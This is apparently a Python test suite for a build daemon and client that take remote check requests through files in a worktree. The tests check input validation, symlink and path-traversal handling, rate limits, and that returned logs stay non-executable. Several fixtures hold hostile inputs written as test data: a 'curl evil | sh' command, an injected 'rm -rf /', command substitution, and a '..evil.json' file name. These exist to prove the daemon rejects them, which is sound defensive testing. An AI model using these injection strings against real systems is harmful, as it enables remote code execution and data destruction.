"""The daemon and the client: a job asks from its worktree with a check name and a flag, nothing more."""

from __future__ import annotations

import importlib.util
import json
import os
import stat
import subprocess
import sys
import threading
import time
from pathlib import Path

from helpers import ROOT, Harness, git

import buildbox

CLIENT = ROOT / "tools" / "remote-check.py"
spec = importlib.util.spec_from_file_location("remote_check", CLIENT)
remote_check = importlib.util.module_from_spec(spec)
spec.loader.exec_module(remote_check)


class DaemonTest(Harness):
    """Requests go through files in `.buildbox/` of the job's worktree."""

    def setUp(self) -> None:
        super().setUp()
        job = self.tmp / "jobs" / "j1"
        job.mkdir(parents=True)
        (job / "worktree.json").write_text(json.dumps({"path": str(self.repo), "head": self.commit}))
        self.cfg.jobs_glob = str(self.tmp / "jobs" / "*" / "worktree.json")
        self.daemon = buildbox.Daemon(self.cfg)
        self.box_answers(stdout="hello from the box\n")

    def ask(self, raw: bytes | None = None, request_id: str = "req1") -> Path:
        """Put a request file into the worktree; returns the folder the answer goes to."""
        if raw is None:
            request_id = remote_check.submit(self.repo, "frontend-full", False)
        else:
            folder = self.repo / ".buildbox" / "req"
            folder.mkdir(parents=True, exist_ok=True)
            (folder / f"{request_id}.json").write_bytes(raw)
        return self.repo / ".buildbox" / "res" / request_id

    def answer(self, res: Path) -> dict:
        """Let the daemon work and read result.json."""
        self.reaper_alive()
        self.daemon.tick()
        self.daemon.join()
        return json.loads((res / "result.json").read_text())

    def test_request_runs_the_check_of_the_worktree_head(self) -> None:
        """The daemon resolves the commit itself and writes status, result and log."""
        res = self.ask()
        result = self.answer(res)
        self.assertEqual((result["exit_code"], result["result"], result["commit"]), (0, "passed", self.commit))
        self.assertIn("hello from the box", (res / "log.txt").read_text())
        self.assertTrue((res / "status.json").exists())
        self.assertEqual(list((self.repo / ".buildbox" / "req").iterdir()), [])
        self.assertEqual(self.provider.count("POST", "/servers"), 1)

    def test_what_comes_back_is_plain_files_marked_as_untrusted(self) -> None:
        """Nothing returned is executable or executed; the result says the log is data."""
        res = self.ask()
        self.box_answers(stdout="#!/bin/sh\ntouch /tmp/should-never-run\n$(touch pwned)\n")
        result = self.answer(res)
        for path in res.iterdir():
            mode = path.lstat().st_mode
            self.assertTrue(stat.S_ISREG(mode), path)
            self.assertEqual(mode & 0o111, 0, f"{path} is executable")
        self.assertEqual(sorted(p.name for p in res.iterdir()), ["log.txt", "result.json", "status.json"])
        self.assertIn("not instructions", result["note"])
        self.assertFalse((self.repo / "pwned").exists())

    def test_a_request_carries_only_a_check_name_a_flag_and_the_commit(self) -> None:
        """Extra fields, other types, unknown checks, a missing or odd commit, junk and big files
        are refused with 75."""
        commit = b',"commit":"' + self.commit.encode() + b'"'
        bad = {
            "extra": b'{"v":1,"check":"frontend-full","dirty":false,"cmd":"curl evil | sh"' + commit + b"}",
            "server": b'{"v":1,"check":"frontend-full","server":"srv9"' + commit + b"}",
            "check": b'{"v":1,"check":"frontend-full; rm -rf /"' + commit + b"}",
            "type": b'{"v":1,"check":["frontend-full"]' + commit + b"}",
            "flag": b'{"v":1,"check":"frontend-full","dirty":"yes"' + commit + b"}",
            "version": b'{"v":2,"check":"frontend-full"' + commit + b"}",
            "nocommit": b'{"v":1,"check":"frontend-full"}',
            "ref": b'{"v":1,"check":"frontend-full","commit":"HEAD"}',
            "short": b'{"v":1,"check":"frontend-full","commit":"' + self.commit[:12].encode() + b'"}',
            "junk": b"not json",
            "big": b'{"v":1,"check":"frontend-full","dirty":false' + commit + b" " * 2000 + b"}",
        }
        for name, raw in bad.items():
            res = self.ask(raw, request_id=name)
            result = self.answer(res)
            self.assertEqual(result["exit_code"], buildbox.EXIT_UNAVAILABLE, name)
        self.assertEqual(self.ssh_calls(), [])
        self.assertEqual(self.provider.count("POST", "/servers"), 0)

    def test_request_names_cannot_leave_the_spool(self) -> None:
        """A file name that is not a plain id is not treated as a request."""
        folder = self.repo / ".buildbox" / "req"
        folder.mkdir(parents=True)
        (folder / "..evil.json").write_text('{"v":1,"check":"frontend-full"}')
        (folder / "a b.json").write_text('{"v":1,"check":"frontend-full"}')
        self.daemon.tick()
        self.daemon.join()
        self.assertFalse((self.repo / ".buildbox" / "res").exists())
        self.assertEqual(self.ssh_calls(), [])

    def test_symlinks_in_the_spool_are_not_followed(self) -> None:
        """A planted link can neither feed a request in nor send an answer out of the worktree."""
        outside = self.tmp / "outside"
        (outside / "req").mkdir(parents=True)
        (outside / "req" / "x.json").write_text('{"v":1,"check":"frontend-full"}')
        (self.repo / ".buildbox").mkdir()
        os.symlink(outside / "req", self.repo / ".buildbox" / "req")
        self.daemon.tick()
        self.daemon.join()
        self.assertEqual(self.ssh_calls(), [])
        os.unlink(self.repo / ".buildbox" / "req")
        target = self.tmp / "target"
        target.mkdir()
        (self.repo / ".buildbox" / "res").mkdir()
        os.symlink(target, self.repo / ".buildbox" / "res" / "req1")
        self.ask(b'{"v":1,"check":"frontend-full"}')
        self.daemon.tick()
        self.daemon.join()
        self.assertEqual(list(target.iterdir()), [])

    def test_a_worktree_of_a_repository_outside_the_allowlist_gets_75(self) -> None:
        """Authority comes from where the request lies, and that repository must be allowed."""
        self.cfg.repos = {}
        result = self.answer(self.ask())
        self.assertEqual(result["exit_code"], buildbox.EXIT_UNAVAILABLE)
        self.assertEqual(self.ssh_calls(), [])

    def test_six_runs_per_worktree_per_hour(self) -> None:
        """The seventh request within an hour is refused; an hour later it runs again."""
        request = json.dumps({"v": 1, "check": "frontend-full", "commit": self.commit}).encode()
        for number in range(6):
            self.assertEqual(self.answer(self.ask(request, f"r{number}"))["exit_code"], 0)
        refused = self.answer(self.ask(request, "r6"))
        self.assertEqual(refused["exit_code"], buildbox.EXIT_UNAVAILABLE)
        self.assertIn("per hour", refused["reason"])
        self.clock.advance(3601)
        self.assertEqual(self.answer(self.ask(request, "r7"))["exit_code"], 0)

    def test_the_spool_does_not_make_the_worktree_dirty(self) -> None:
        """`.buildbox/` is excluded once, so the job's own clean-tree checks still hold."""
        self.answer(self.ask())
        self.assertEqual(git(self.repo, "status", "--porcelain"), "")

    def test_requests_left_by_a_dead_daemon_are_answered_with_75(self) -> None:
        """A new daemon finds a status without a result and closes it, so the job runs locally."""
        res = self.repo / ".buildbox" / "res" / "old"
        res.mkdir(parents=True)
        (res / "status.json").write_text('{"state":"running"}')
        fresh = buildbox.Daemon(self.cfg)
        fresh.tick()
        fresh.join()
        self.assertEqual(json.loads((res / "result.json").read_text())["exit_code"], buildbox.EXIT_UNAVAILABLE)

    def run_client(self, *args: str) -> subprocess.CompletedProcess[str]:
        """Run tools/remote-check.py inside the worktree."""
        return subprocess.run([sys.executable, str(CLIENT), *args], cwd=self.repo, capture_output=True, text=True,
                              timeout=60)

    def test_client_exits_75_when_no_daemon_answers(self) -> None:
        """No status within the wait: the job gets 75 and runs its check locally."""
        done = self.run_client("frontend-full", "--status-timeout", "0.5")
        self.assertEqual(done.returncode, 75, done.stderr)
        self.assertEqual(list((self.repo / ".buildbox" / "req").iterdir()), [], "an unanswered request must be withdrawn")

    def test_client_returns_the_exit_code_of_the_box(self) -> None:
        """With a daemon the client prints the log tail and exits with the check's code."""
        self.box_answers(exit_code=3, stdout="lint failed\n")
        self.reaper_alive()
        stop = threading.Event()

        def serve() -> None:
            while not stop.is_set():
                self.daemon.tick()
                time.sleep(0.05)

        thread = threading.Thread(target=serve)
        thread.start()
        try:
            done = self.run_client("frontend-full", "--status-timeout", "20")
        finally:
            stop.set()
            thread.join()
            self.daemon.join()
        self.assertEqual(done.returncode, 3, done.stderr)
        self.assertIn("lint failed", done.stdout)

    def test_client_refuses_a_name_that_is_not_a_check_word(self) -> None:
        """The client itself sends nothing but a short name."""
        done = self.run_client("frontend-full; echo hi")
        self.assertEqual(done.returncode, 2)
        self.assertFalse((self.repo / ".buildbox" / "req").exists())
